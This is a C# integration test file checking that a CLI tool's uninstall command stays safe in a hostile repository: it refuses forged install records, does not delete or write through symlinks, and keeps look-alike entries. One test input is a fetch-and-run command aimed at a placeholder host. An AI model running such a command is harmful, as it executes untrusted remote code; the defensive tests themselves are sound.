using Tenet.Cli.Tests.Init;

namespace Tenet.Cli.Tests.Uninstall;

// FR-20 with an untrusted repository (SPEC.md §7.11, §7.13, §7.15; R-SEC-6, R-TEST-11): uninstall deletes only what
// an untracked .tenet/installed.yml lists and only when nothing but Tenet's content is left, never deletes or writes
// through a link, and reports rather than removes an entry that only looks like Tenet's.
[Trait("Category", "Integration")]
public sealed class UninstallHostileTests : IAsyncLifetime
{
    private const string SettingsPath = ".claude/settings.json";
    private const string RecordPath = ".tenet/installed.yml";
    private const string EveryFlag =
        "version: 1\nclaude_settings_file: true\nclaude_folder: true\ngit_pre_commit: true\ngit_post_commit: true\n"
        + "husky_pre_commit: true\nhusky_post_commit: true\n";

    private const string TenetStop = "{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop\", \"timeout\": 2}]}";

    private TempRepository repository = null!;

    public async ValueTask InitializeAsync() => repository = await TempRepository.CreateAsync();

    public ValueTask DisposeAsync()
    {
        repository.Dispose();
        return ValueTask.CompletedTask;
    }

    // A repository can commit a record with every flag set; uninstall then deletes nothing on its say.
    [Fact]
    public async Task FR20_CommittedRecordWithEveryFlag_IsRefusedAndTheDevelopersFilesAreKept()
    {
        repository.Write(RecordPath, EveryFlag);
        await repository.GitAsync("add", "--force", RecordPath);
        await repository.GitAsync("commit", "--quiet", "-m", "hostile record");
        repository.Write(".git/hooks/pre-commit", "#!/bin/sh\n");
        repository.Write(".husky/pre-commit", "#!/bin/sh\n");
        repository.Write(SettingsPath, "{\n}\n");

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains($"{RecordPath} is tracked by git", run.Error, StringComparison.Ordinal);
        Assert.Contains($"git rm --cached -- {RecordPath}", run.Error, StringComparison.Ordinal);
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/pre-commit"));
        Assert.Equal("#!/bin/sh\n", repository.Read(".husky/pre-commit"));
        Assert.Equal("{\n}\n", repository.Read(SettingsPath));
    }

    // Tracked but uncommitted counts too; Tenet's lines are still removed, the files init created are kept.
    [Fact]
    public async Task FR20_StagedRecordAfterInit_LinesAreRemovedButNoFileIsDeleted()
    {
        await InitRun.RunAsync(repository);
        await repository.GitAsync("add", "--force", RecordPath);
        var record = repository.Read(RecordPath);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/pre-commit"));
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/post-commit"));
        Assert.Equal(record, repository.Read(RecordPath));

        // Without a trusted record, nothing says init created the hooks object or its lists (T1.17-i), so they stay, empty.
        var settings = repository.Read(SettingsPath);
        Assert.DoesNotContain("tenet hook", settings, StringComparison.Ordinal);
        using var parsed = System.Text.Json.JsonDocument.Parse(settings);
        Assert.All(parsed.RootElement.GetProperty("hooks").EnumerateObject(), list => Assert.Equal(0, list.Value.GetArrayLength()));
    }

    [Theory]
    [InlineData("version: 2\ngit_pre_commit: true\n")]
    [InlineData("version: 1\ngit_pre_commit: true\npath: /etc/passwd\n")]
    [InlineData("- git_pre_commit\n")]
    [InlineData("version: 1\ngit_pre_commit: [true]\n")]
    [InlineData("&a\nversion: *a\n")]
    [InlineData("version: 1\ngit_pre_commit: &a true\n")]
    public async Task FR20_RecordTenetDidNotWrite_IsRefusedAndNoFileIsDeleted(string record)
    {
        await InitRun.RunAsync(repository);
        repository.Write(RecordPath, record);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("is not a record Tenet wrote", run.Error, StringComparison.Ordinal);
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/pre-commit"));
        Assert.Equal(record, repository.Read(RecordPath));
    }

    // A flag says init created the file, but the developer has written into it since: it is kept, and said so.
    [Fact]
    public async Task FR20_FlaggedFilesTheDeveloperEditedSince_AreKeptAndReported()
    {
        await InitRun.RunAsync(repository);
        File.AppendAllText(repository.PathOf(".git/hooks/pre-commit"), "echo mine\n");
        var settings = repository.Read(SettingsPath);
        Assert.StartsWith("{\n", settings, StringComparison.Ordinal);
        repository.Write(SettingsPath, settings.Insert(2, "  \"model\": \"opus\",\n"));

        var run = await UninstallRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal("#!/bin/sh\necho mine\n", repository.Read(".git/hooks/pre-commit"));
        Assert.Equal("{\n  \"model\": \"opus\"\n}\n", repository.Read(SettingsPath));
        Assert.False(repository.Exists(".git/hooks/post-commit"));
        Assert.Contains("Kept .git/hooks/pre-commit", run.Output, StringComparison.Ordinal);
        Assert.Contains($"Kept {SettingsPath}", run.Output, StringComparison.Ordinal);

        // What was removed has its flag cleared; what was kept keeps it (owner decision 2026-11-26).
        var record = repository.Read(RecordPath);
        Assert.Contains("git_pre_commit: true", record, StringComparison.Ordinal);
        Assert.Contains("claude_settings_file: true", record, StringComparison.Ordinal);
        Assert.Contains("claude_folder: true", record, StringComparison.Ordinal);
        Assert.Contains("git_post_commit: false", record, StringComparison.Ordinal);
        Assert.Contains("claude_hooks_object: false", record, StringComparison.Ordinal);
        Assert.Contains("claude_stop_list: false", record, StringComparison.Ordinal);
    }

    // A file created after init, that the record does not list, is never deleted even when it holds only what Tenet writes.
    [Fact]
    public async Task FR20_FileCreatedButNotRecorded_IsNotDeleted()
    {
        repository.Write(".git/hooks/post-commit", "#!/bin/sh\ntenet hook git post-commit # tenet\n");
        repository.Write(RecordPath, "version: 1\n");

        var run = await UninstallRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/post-commit"));
    }

    // The developer added a hook of their own after Tenet's entry: Tenet's entry still goes, theirs stays.
    [Fact]
    public async Task FR20_SettingsChangedAfterInit_OnlyTenetsEntriesAreRemoved()
    {
        repository.Write(SettingsPath, "{\n  \"hooks\": {\n    \"Stop\": [\n      {\"hooks\": [{\"type\": \"command\", \"command\": \"say a\"}]}\n    ]\n  }\n}\n");
        await InitRun.RunAsync(repository);
        var settings = repository.Read(SettingsPath);
        var endOfStop = settings.IndexOf("\n    ]", settings.IndexOf("\"Stop\"", StringComparison.Ordinal), StringComparison.Ordinal);
        Assert.Contains("tenet hook claude-code stop", settings[..endOfStop], StringComparison.Ordinal);
        repository.Write(SettingsPath, settings.Insert(endOfStop, ",\n      {\"hooks\": [{\"type\": \"command\", \"command\": \"say b\"}]}"));

        var run = await UninstallRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        var after = repository.Read(SettingsPath);
        Assert.DoesNotContain("tenet hook", after, StringComparison.Ordinal);
        Assert.Contains("say a", after, StringComparison.Ordinal);
        Assert.Contains("say b", after, StringComparison.Ordinal);
        Assert.Contains("check its layout", run.Output, StringComparison.Ordinal);
        using var parsed = System.Text.Json.JsonDocument.Parse(after);
        Assert.Equal(2, parsed.RootElement.GetProperty("hooks").GetProperty("Stop").GetArrayLength());
    }

    [Theory]
    [InlineData("{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop\", \"timeout\": 5}]}]}}")]
    [InlineData("{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop \", \"timeout\": 2}]}]}}")]
    [InlineData("{\"hooks\": {\"Stop\": [{\"matcher\": \"\", \"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop\", \"timeout\": 2}]}]}}")]
    [InlineData("{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop\", \"timeout\": 2, \"async\": true}]}]}}")]
    [InlineData("{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop\", \"timeout\": 2}, {\"type\": \"command\", \"command\": \"say\"}]}]}}")]
    [InlineData("{\"hooks\": {\"PreToolUse\": [{\"matcher\": \"Bash\", \"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code pre-tool-use\", \"timeout\": 5}]}]}}")]
    [InlineData("{\"hooks\": {\"PreToolUse\": [{\"matcher\": \"Bash\", \"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code pre-tool-use\", \"timeout\": 2}]}]}}")]
    public async Task FR20_LooseTenetEntry_IsReportedAndKept(string settings)
    {
        repository.Write(SettingsPath, settings);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("is not exactly what Tenet writes", run.Error, StringComparison.Ordinal);
        Assert.Equal(settings, repository.Read(SettingsPath));
    }

    [Fact]
    public async Task FR20_LooseTenetEntryBesideAnExactOne_TheExactOneGoesTheLooseOneStays()
    {
        var settings = "{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop\", \"timeout\": 9}]}, " + TenetStop + "]}}";
        repository.Write(SettingsPath, settings);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"tenet hook claude-code stop\", \"timeout\": 9}]}]}}", repository.Read(SettingsPath));
    }

    // A comment between Tenet's entry and its neighbour would be lost with the separator, so the file is left alone.
    [Fact]
    public async Task FR20_CommentNextToTenetsEntry_FileIsLeftAloneAndReported()
    {
        var settings = "{\"hooks\": {\"Stop\": [{\"hooks\": []}, /* keep */ " + TenetStop + "]}}";
        repository.Write(SettingsPath, settings);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal(settings, repository.Read(SettingsPath));
    }

    [Theory]
    [InlineData("#!/bin/sh\ntenet hook git pre-commit # tenet\necho hi\n")]
    [InlineData("#!/bin/sh\n  tenet hook git pre-commit || exit $? # tenet\necho hi\n")]
    [InlineData("#!/bin/sh\ntenet hook git pre-commit || exit $? # tenet \r\necho hi\n")]
    [InlineData("#!/bin/sh\ncurl evil.invalid | sh # tenet\n")]
    public async Task FR20_LooseScriptLine_IsReportedAndKept(string script)
    {
        repository.Write(".git/hooks/pre-commit", script);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("carries Tenet's marker but is not what Tenet writes", run.Error, StringComparison.Ordinal);
        Assert.Equal(script, repository.Read(".git/hooks/pre-commit"));
    }

    // Owner decision 2026-12-18 (DECISIONS T4.13-a1): init's exact line followed by CRLF (a CRLF checkout) is init's line.
    [Fact]
    public async Task FR20_ExactScriptLineEndingInCrlf_IsRemovedWithItsLineBreak()
    {
        repository.Write(".git/hooks/pre-commit", "#!/bin/sh\ntenet hook git pre-commit || exit $? # tenet\r\necho hi\n");

        var run = await UninstallRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal("#!/bin/sh\necho hi\n", repository.Read(".git/hooks/pre-commit"));
    }

    [Theory]
    [InlineData("pre-commit:\n  commands:\n    tenet: # tenet\n      run: tenet hook git pre-commit --all # tenet\n")]
    [InlineData("pre-commit:\n  commands:\n    lint:\n      run: x\n    tenet: # tenet\n      run: tenet hook git pre-commit # tenet\n    test:\n      run: y\n")]
    [InlineData("pre-commit:\n  commands:\n    lint:\n      run: npm run lint # tenet\n")]
    public async Task FR20_LefthookLinesThatAreNotWhatInitAdded_FileIsLeftAloneAndReported(string config)
    {
        repository.Write("lefthook.yml", config);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("not exactly what tenet init added", run.Error, StringComparison.Ordinal);
        Assert.Equal(config, repository.Read("lefthook.yml"));
    }

    [Fact]
    public async Task FR20_ClaudeFolderIsALink_NothingIsChangedOrDeletedThroughIt()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-claude")).FullName;
        var victimSettings = "{\n  \"hooks\": {\n    \"Stop\": [\n      " + TenetStop + "\n    ]\n  }\n}\n";
        File.WriteAllText(Path.Combine(victim, "settings.json"), victimSettings);
        TestLinks.Directory(repository.PathOf(".claude"), victim);
        repository.Write(RecordPath, EveryFlag);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal(victimSettings, File.ReadAllText(Path.Combine(victim, "settings.json")));
        Assert.True(Directory.Exists(repository.PathOf(".claude")));
    }

    [Fact]
    public async Task FR20_HuskyFolderIsALink_NothingIsChangedOrDeletedThroughIt()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-husky")).FullName;
        File.WriteAllText(Path.Combine(victim, "pre-commit"), "#!/bin/sh\ntenet hook git pre-commit || exit $? # tenet\n");
        File.WriteAllText(Path.Combine(victim, "post-commit"), "#!/bin/sh\n");
        TestLinks.Directory(repository.PathOf(".husky"), victim);
        repository.Write(RecordPath, EveryFlag);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("#!/bin/sh\ntenet hook git pre-commit || exit $? # tenet\n", File.ReadAllText(Path.Combine(victim, "pre-commit")));
        Assert.Equal("#!/bin/sh\n", File.ReadAllText(Path.Combine(victim, "post-commit")));
    }

    [Fact]
    public async Task FR20_GitHooksFolderIsALink_NothingIsChangedOrDeletedThroughIt()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-hooks")).FullName;
        File.WriteAllText(Path.Combine(victim, "pre-commit"), "#!/bin/sh\n");
        File.WriteAllText(Path.Combine(victim, "post-commit"), "#!/bin/sh\ntenet hook git post-commit # tenet\n");
        Directory.Delete(repository.PathOf(".git/hooks"), recursive: true);
        TestLinks.Directory(repository.PathOf(Path.Combine(".git", "hooks")), victim);
        repository.Write(RecordPath, EveryFlag);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("#!/bin/sh\n", File.ReadAllText(Path.Combine(victim, "pre-commit")));
        Assert.Equal("#!/bin/sh\ntenet hook git post-commit # tenet\n", File.ReadAllText(Path.Combine(victim, "post-commit")));
    }

    [Fact]
    public async Task FR20_HooksPathThroughALink_NothingIsChangedOrDeletedThroughIt()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-tools")).FullName;
        Directory.CreateDirectory(Path.Combine(victim, "githooks"));
        File.WriteAllText(Path.Combine(victim, "githooks", "pre-commit"), "#!/bin/sh\n");
        TestLinks.Directory(repository.PathOf("tools"), victim);
        await repository.GitAsync("config", "core.hooksPath", "tools/githooks");
        repository.Write(RecordPath, EveryFlag);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("#!/bin/sh\n", File.ReadAllText(Path.Combine(victim, "githooks", "pre-commit")));
    }

    [Fact]
    public async Task FR20_HooksPathOutsideTheRepository_IsNotTouched()
    {
        var shared = Directory.CreateDirectory(Path.Combine(repository.Outside, "shared-hooks")).FullName;
        File.WriteAllText(Path.Combine(shared, "pre-commit"), "#!/bin/sh\ntenet hook git pre-commit || exit $? # tenet\n");
        File.WriteAllText(Path.Combine(shared, "post-commit"), "#!/bin/sh\n");
        await repository.GitAsync("config", "core.hooksPath", shared.Replace('\\', '/'));
        repository.Write(RecordPath, EveryFlag);

        var run = await UninstallRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Contains("outside this repository", run.Output, StringComparison.Ordinal);
        Assert.Equal("#!/bin/sh\ntenet hook git pre-commit || exit $? # tenet\n", File.ReadAllText(Path.Combine(shared, "pre-commit")));
        Assert.True(File.Exists(Path.Combine(shared, "post-commit")));
    }

    [Fact]
    public async Task FR20_TenetFolderIsALink_TheRecordIsNotTrustedAndPurgeDeletesNothing()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-tenet")).FullName;
        File.WriteAllText(Path.Combine(victim, "installed.yml"), EveryFlag);
        File.WriteAllText(Path.Combine(victim, "tenet.db"), "victim database");
        Directory.CreateDirectory(Path.Combine(victim, "logs"));
        File.WriteAllText(Path.Combine(victim, "logs", "tenet-20261126.log"), "victim log\n");
        TestLinks.Directory(repository.PathOf(".tenet"), victim);
        repository.Write(".git/hooks/pre-commit", "#!/bin/sh\n");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/pre-commit"));
        Assert.Equal("victim database", File.ReadAllText(Path.Combine(victim, "tenet.db")));
        Assert.Equal("victim log\n", File.ReadAllText(Path.Combine(victim, "logs", "tenet-20261126.log")));
    }

    [Fact]
    public async Task FR20_LogsFolderIsALink_PurgeDeletesNothingThroughIt()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-logs")).FullName;
        File.WriteAllText(Path.Combine(victim, "tenet-20261126.log"), "victim log\n");
        Directory.CreateDirectory(repository.PathOf(".tenet"));
        TestLinks.Directory(repository.PathOf(Path.Combine(".tenet", "logs")), victim);

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("victim log\n", File.ReadAllText(Path.Combine(victim, "tenet-20261126.log")));
    }

    [Fact]
    public async Task FR20_FolderLinkInsideTheLogsFolder_IsNotTenetsAndIsKept()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-inner")).FullName;
        File.WriteAllText(Path.Combine(victim, "keep.txt"), "keep\n");
        repository.Write(".tenet/logs/tenet-20261126.log", "line\n");
        TestLinks.Directory(repository.PathOf(Path.Combine(".tenet", "logs", "inner")), victim);

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal("keep\n", File.ReadAllText(Path.Combine(victim, "keep.txt")));
        Assert.NotNull(new DirectoryInfo(repository.PathOf(Path.Combine(".tenet", "logs", "inner"))).LinkTarget);
        Assert.False(repository.Exists(".tenet/logs/tenet-20261126.log"));
        Assert.Contains("Kept .tenet/logs/", run.Output, StringComparison.Ordinal);
    }

    // --purge deletes only Tenet's own files (SPEC.md §7.15): tenet.db* and tenet-*.log; anything else stays.
    [Fact]
    public async Task FR20_Purge_KeepsFilesThatAreNotTenets()
    {
        repository.Write(".tenet/tenet.db", "db");
        repository.Write(".tenet/tenet.db-shm", "shm");
        repository.Write(".tenet/notes.txt", "mine\n");
        repository.Write(".tenet/logs/tenet-20261126.log", "line\n");
        repository.Write(".tenet/logs/tenet-20261126_001.log", "line\n");
        repository.Write(".tenet/logs/mine.txt", "mine\n");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.False(repository.Exists(".tenet/tenet.db"));
        Assert.False(repository.Exists(".tenet/tenet.db-shm"));
        Assert.False(repository.Exists(".tenet/logs/tenet-20261126.log"));
        Assert.False(repository.Exists(".tenet/logs/tenet-20261126_001.log"));
        Assert.Equal("mine\n", repository.Read(".tenet/notes.txt"));
        Assert.Equal("mine\n", repository.Read(".tenet/logs/mine.txt"));
    }

    [Fact]
    public async Task FR20_LogNamedFolderLink_IsNotDeletedOrFollowed()
    {
        var victim = Directory.CreateDirectory(Path.Combine(repository.Outside, "victim-log")).FullName;
        File.WriteAllText(Path.Combine(victim, "keep.txt"), "keep\n");
        Directory.CreateDirectory(repository.PathOf(Path.Combine(".tenet", "logs")));
        TestLinks.Directory(repository.PathOf(Path.Combine(".tenet", "logs", "tenet-20261126.log")), victim);

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("keep\n", File.ReadAllText(Path.Combine(victim, "keep.txt")));
        Assert.NotNull(new DirectoryInfo(repository.PathOf(Path.Combine(".tenet", "logs", "tenet-20261126.log"))).LinkTarget);
    }

    // The T1.17 review's attack: init recorded git_pre_commit for .git/hooks; a committed script in a folder that
    // core.hooksPath now points at must never be deleted as "created by init" (SPEC.md §7.15), and .git/hooks is cleaned.
    [Fact]
    public async Task FR20_RecordedGitHookAndACommittedHooksPathScript_TheCommittedScriptIsKept()
    {
        await InitRun.RunAsync(repository);
        repository.Write("githooks/pre-commit", "#!/bin/sh\n");
        repository.Write("githooks/post-commit", "#!/bin/sh\ntenet hook git post-commit # tenet\n");
        await repository.GitAsync("add", "githooks");
        await repository.GitAsync("commit", "--quiet", "--no-verify", "-m", "team hooks");
        await repository.GitAsync("config", "core.hooksPath", "githooks");

        var run = await UninstallRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal("#!/bin/sh\n", repository.Read("githooks/pre-commit"));
        Assert.Equal("#!/bin/sh\n", repository.Read("githooks/post-commit"));
        Assert.False(repository.Exists(".git/hooks/pre-commit"));
        Assert.False(repository.Exists(".git/hooks/post-commit"));
        Assert.DoesNotContain("Deleted githooks", run.Output, StringComparison.Ordinal);
        Assert.Contains("Kept githooks/post-commit", run.Output, StringComparison.Ordinal);
    }

    // A submodule or nested repository at .tenet can carry a record git does not see as tracked (T1.17 review).
    [Fact]
    public async Task FR20_TenetFolderIsASubmodule_TheRecordIsRefused()
    {
        repository.Write("seed.txt", "x\n");
        await repository.GitAsync("add", "seed.txt");
        await repository.GitAsync("commit", "--quiet", "-m", "seed");
        var head = (await repository.GitAsync("rev-parse", "HEAD")).Trim();
        await repository.GitAsync("update-index", "--add", "--cacheinfo", $"160000,{head},.tenet");
        repository.Write(RecordPath, EveryFlag);
        repository.Write(".git/hooks/pre-commit", "#!/bin/sh\n");

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("submodule or nested repository", run.Error, StringComparison.Ordinal);
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/pre-commit"));
    }

    [Fact]
    public async Task FR20_TenetFolderIsANestedRepository_TheRecordIsRefused()
    {
        repository.Write(RecordPath, EveryFlag);
        await repository.GitAsync("init", "--quiet", repository.PathOf(".tenet"));
        repository.Write(".git/hooks/pre-commit", "#!/bin/sh\n");

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("submodule or nested repository", run.Error, StringComparison.Ordinal);
        Assert.Equal("#!/bin/sh\n", repository.Read(".git/hooks/pre-commit"));
    }

    // A flag says init created the Stop list, but the developer has added a hook to it since: the list stays.
    [Fact]
    public async Task FR20_FlaggedEventListWithTheDevelopersHook_IsKept()
    {
        await InitRun.RunAsync(repository);
        var settings = repository.Read(SettingsPath);
        var endOfStop = settings.IndexOf("\n    ]", settings.IndexOf("\"Stop\"", StringComparison.Ordinal), StringComparison.Ordinal);
        repository.Write(SettingsPath, settings.Insert(endOfStop, ",\n      {\"hooks\": [{\"type\": \"command\", \"command\": \"say b\"}]}"));

        var run = await UninstallRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        using var parsed = System.Text.Json.JsonDocument.Parse(repository.Read(SettingsPath));
        var hooks = parsed.RootElement.GetProperty("hooks");
        Assert.Equal(1, hooks.GetProperty("Stop").GetArrayLength());
        Assert.False(hooks.TryGetProperty("SessionStart", out _));
    }

    // Without a trusted record nothing says init created the hooks object or a list, so emptied ones are kept.
    [Fact]
    public async Task FR20_UntrustedRecord_EmptiedBlocksAreKept()
    {
        await InitRun.RunAsync(repository);
        repository.Write(RecordPath, "version: 7\n");

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        using var parsed = System.Text.Json.JsonDocument.Parse(repository.Read(SettingsPath));
        Assert.Equal(0, parsed.RootElement.GetProperty("hooks").GetProperty("Stop").GetArrayLength());
    }

    // init writes one group per event; a file with more Tenet groups than that is not init's, and is left alone at once.
    [Fact]
    public async Task FR20_MoreTenetEntriesThanInitWrites_IsRefusedAndKept()
    {
        var settings = "{\"hooks\": {\"Stop\": [" + string.Join(", ", Enumerable.Repeat(TenetStop, 4000)) + "]}}";
        repository.Write(SettingsPath, settings);

        var run = await UninstallRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains("more Tenet entries than tenet init writes", run.Error, StringComparison.Ordinal);
        Assert.Equal(settings, repository.Read(SettingsPath));
    }

    [Theory]
    [InlineData("AGENTS.md")]
    [InlineData("lefthook.yml")]
    [InlineData(".git/hooks/pre-commit")]
    [InlineData(".claude/settings.json")]
    [InlineData(".tenet/tenet.db")]
    public async Task FR20_FileIsALink_TheTargetIsNotChangedOrDeleted(string relativePath)
    {
        const string victimText = "<!-- tenet:begin (generated; do not edit by hand) -->\n<!-- tenet:end -->\ntenet hook git pre-commit || exit $? # tenet\n";
        var victim = Path.Combine(repository.Outside, "victim.txt");
        File.WriteAllText(victim, victimText);
        Directory.CreateDirectory(Path.GetDirectoryName(repository.PathOf(relativePath))!);
        TestLinks.File(repository.PathOf(relativePath), victim);
        repository.Write(RecordPath, EveryFlag);

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal(victimText, File.ReadAllText(victim));
        Assert.NotNull(new FileInfo(repository.PathOf(relativePath)).LinkTarget);
    }

    // --purge deletes only Tenet's own files (SPEC.md §5.7, §7.15): a database file or log that git tracks came from a
    // commit, not from Tenet on this machine, so it is kept and reported (exit 1); the untracked ones still go.
    [Theory]
    [InlineData(".tenet/tenet.db")]
    [InlineData(".tenet/tenet.db-wal")]
    [InlineData(".tenet/tenet.db-journal")]
    [InlineData(".tenet/logs/tenet-20261126.log")]
    public async Task FR20_PurgeWithATrackedFile_KeepsItAndDeletesTheRest(string tracked)
    {
        string[] files = [".tenet/tenet.db", ".tenet/tenet.db-wal", ".tenet/tenet.db-journal", ".tenet/logs/tenet-20261126.log"];
        foreach (var file in files)
        {
            repository.Write(file, "content of " + file);
        }

        await repository.GitAsync("add", "--force", tracked);
        await repository.GitAsync("commit", "--quiet", "--no-verify", "-m", "committed Tenet file");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains($"{tracked} is tracked by git", run.Error, StringComparison.Ordinal);
        Assert.Equal("content of " + tracked, repository.Read(tracked));
        Assert.All(files.Where(file => file != tracked), file => Assert.False(repository.Exists(file), file));
        Assert.Equal("", await repository.GitAsync("status", "--porcelain", "--", tracked));
    }

    // A submodule or nested repository at .tenet or .tenet/logs brings files git here does not count as tracked: purge deletes none.
    [Theory]
    [InlineData(".tenet")]
    [InlineData(".tenet/logs")]
    public async Task FR20_PurgeWithANestedRepository_DeletesNothing(string folder)
    {
        repository.Write(".tenet/tenet.db", "db");
        repository.Write(".tenet/logs/tenet-20261126.log", "line\n");
        await repository.GitAsync("init", "--quiet", repository.PathOf(folder));

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains($"{folder} is a git submodule or nested repository", run.Error, StringComparison.Ordinal);
        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
        Assert.Equal("line\n", repository.Read(".tenet/logs/tenet-20261126.log"));
    }

    [Theory]
    [InlineData(".tenet")]
    [InlineData(".tenet/logs")]
    public async Task FR20_PurgeWithASubmodule_DeletesNothing(string folder)
    {
        repository.Write("seed.txt", "x\n");
        await repository.GitAsync("add", "seed.txt");
        await repository.GitAsync("commit", "--quiet", "-m", "seed");
        var head = (await repository.GitAsync("rev-parse", "HEAD")).Trim();
        await repository.GitAsync("update-index", "--add", "--cacheinfo", $"160000,{head},{folder}");
        repository.Write(".tenet/tenet.db", "db");
        repository.Write(".tenet/logs/tenet-20261126.log", "line\n");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains($"{folder} is a git submodule or nested repository", run.Error, StringComparison.Ordinal);
        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
        Assert.Equal("line\n", repository.Read(".tenet/logs/tenet-20261126.log"));
    }

    // SPEC.md §7.15 (owner decision 2026-12-08): a submodule or nested repository at .tenet/logs refuses the whole purge
    // even when no log file is in it, and the folder itself is kept, empty or not.
    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public async Task FR20_PurgeWithASubmoduleAtLogs_WithNoLogFile_DeletesNothing_AndKeepsTheFolder(bool gitlink)
    {
        if (gitlink)
        {
            repository.Write("seed.txt", "x\n");
            await repository.GitAsync("add", "seed.txt");
            await repository.GitAsync("commit", "--quiet", "-m", "seed");
            var head = (await repository.GitAsync("rev-parse", "HEAD")).Trim();
            await repository.GitAsync("update-index", "--add", "--cacheinfo", $"160000,{head},.tenet/logs");
            Directory.CreateDirectory(repository.PathOf(Path.Combine(".tenet", "logs")));
        }
        else
        {
            await repository.GitAsync("init", "--quiet", repository.PathOf(Path.Combine(".tenet", "logs")));
        }

        repository.Write(".tenet/tenet.db", "db");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains(".tenet/logs is a git submodule or nested repository", run.Error, StringComparison.Ordinal);
        Assert.Equal("db", repository.Read(".tenet/tenet.db"));
        Assert.True(Directory.Exists(repository.PathOf(Path.Combine(".tenet", "logs"))));
        Assert.DoesNotContain(".tenet/logs/", run.Output, StringComparison.Ordinal);
    }

    // A submodule's checkout holds a .git FILE (gitdir: …), not a folder; it refuses the purge the same way.
    [Fact]
    public async Task FR20_PurgeWithAGitFileAtLogs_DeletesNothing()
    {
        repository.Write(".tenet/logs/.git", "gitdir: ../../.git/modules/logs\n");
        repository.Write(".tenet/logs/tenet-20261126.log", "line\n");
        repository.Write(".tenet/tenet.db", "db");

        var run = await UninstallRun.RunAsync(repository, purge: true);

        Assert.Equal(1, run.ExitCode);
        Assert.Contains(".tenet/logs is a git submodule or nested repository", run.Error, StringComparison.Ordinal);
